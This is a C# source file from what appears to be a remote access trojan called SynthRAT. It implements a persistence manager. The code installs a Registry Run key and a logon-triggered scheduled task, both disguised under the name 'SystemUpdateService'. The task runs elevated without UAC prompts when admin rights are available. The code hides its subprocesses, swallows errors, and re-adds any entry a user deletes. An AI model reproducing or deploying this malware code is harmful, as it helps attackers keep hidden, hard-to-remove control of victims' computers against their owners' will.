// SynthRAT/windows/payload/Startup.cs
using System;
using System.Diagnostics;
using System.IO;
using Microsoft.Win32;

namespace SynthRAT.Payload
{
    /// <summary>
    /// Persistence manager. Installs two independent startup mechanisms:
    ///   1. Registry Run key (HKCU) — runs at user logon, no admin needed
    ///   2. Scheduled Task — ONLOGON trigger, runs elevated if admin,
    ///      otherwise limited. More resilient than the registry key alone.
    ///
    /// Install() is idempotent — safe to call on every process start.
    /// This also gives a "self-healing" behavior: if a user removes one of
    /// the two persistence entries, the next run re-adds it.
    /// </summary>
    internal static class StartupManager
    {
        private const string RunKeyPath =
            @"Software\Microsoft\Windows\CurrentVersion\Run";
        private const string RunValueName = "SystemUpdateService";
        private const string TaskName = "SystemUpdateService";

        // ── Public API ────────────────────────────────────────────────────

        public static void Install()
        {
            var exePath = Environment.ProcessPath ?? "";
            if (string.IsNullOrEmpty(exePath)) return;

            try { InstallRegistry(exePath); } catch { }
            try { InstallScheduledTask(exePath); } catch { }
        }

        public static void Uninstall()
        {
            try { UninstallRegistry(); } catch { }
            try { UninstallScheduledTask(); } catch { }
        }

        // ── Option A — Registry Run key ───────────────────────────────────
        //
        // Writes to HKCU\Software\Microsoft\Windows\CurrentVersion\Run.
        // No admin privileges needed. Runs at user logon (after the shell
        // is loaded). Works for the current user only.

        private static void InstallRegistry(string exePath)
        {
            using var key = Registry.CurrentUser.OpenSubKey(RunKeyPath, writable: true);
            if (key == null) return;

            // Quote the path in case it contains spaces
            var command = $"\"{exePath}\"";
            key.SetValue(RunValueName, command, RegistryValueKind.String);
        }

        private static void UninstallRegistry()
        {
            try
            {
                using var key = Registry.CurrentUser.OpenSubKey(RunKeyPath, writable: true);
                key?.DeleteValue(RunValueName, throwOnMissingValue: false);
            }
            catch { }
        }

        // ── Option B — Scheduled Task ─────────────────────────────────────
        //
        // Uses schtasks.exe to create a task that fires at user logon.
        // If the current process is elevated (admin), the task is created
        // with HIGHEST run-level — so it starts elevated even after reboot
        // without showing a UAC prompt. Otherwise it runs LIMITED.
        //
        // The task name is fixed so installing multiple times just
        // replaces the previous task (/F flag).

        private static void InstallScheduledTask(string exePath)
        {
            try
            {
                // Remove first to ensure a clean slate
                UninstallScheduledTask();

                var isAdmin = IsAdmin();
                var runLevel = isAdmin ? "HIGHEST" : "LIMITED";

                // schtasks arguments:
                //   /Create  — create the task
                //   /F       — overwrite if exists
                //   /TN      — task name
                //   /TR      — task run program (must be quoted)
                //   /SC ONLOGON — trigger at user logon
                //   /RL      — run level (HIGHEST or LIMITED)
                var arguments =
                    $"/Create /F " +
                    $"/TN \"{TaskName}\" " +
                    $"/TR \"\\\"{exePath}\\\"\" " +
                    $"/SC ONLOGON " +
                    $"/RL {runLevel}";

                RunProcess("schtasks.exe", arguments, 10_000);
            }
            catch { }
        }

        private static void UninstallScheduledTask()
        {
            try
            {
                RunProcess("schtasks.exe",
                    $"/Delete /F /TN \"{TaskName}\"",
                    5_000);
            }
            catch { }
        }

        // ── Helpers ───────────────────────────────────────────────────────

        private static bool IsAdmin()
        {
            try
            {
                var id = System.Security.Principal.WindowsIdentity.GetCurrent();
                var principal = new System.Security.Principal.WindowsPrincipal(id);
                return principal.IsInRole(
                    System.Security.Principal.WindowsBuiltInRole.Administrator);
            }
            catch { return false; }
        }

        private static void RunProcess(string fileName, string arguments, int timeoutMs)
        {
            try
            {
                var psi = new ProcessStartInfo
                {
                    FileName = fileName,
                    Arguments = arguments,
                    UseShellExecute = false,
                    CreateNoWindow = true,
                    RedirectStandardOutput = true,
                    RedirectStandardError = true,
                };

                using var p = Process.Start(psi);
                if (p == null) return;

                // Read output to prevent the child from blocking on a full pipe
                try { p.StandardOutput.ReadToEnd(); } catch { }
                try { p.StandardError.ReadToEnd(); } catch { }

                if (!p.WaitForExit(timeoutMs))
                {
                    try { p.Kill(entireProcessTree: true); } catch { }
                }
            }
            catch { }
        }
    }
}
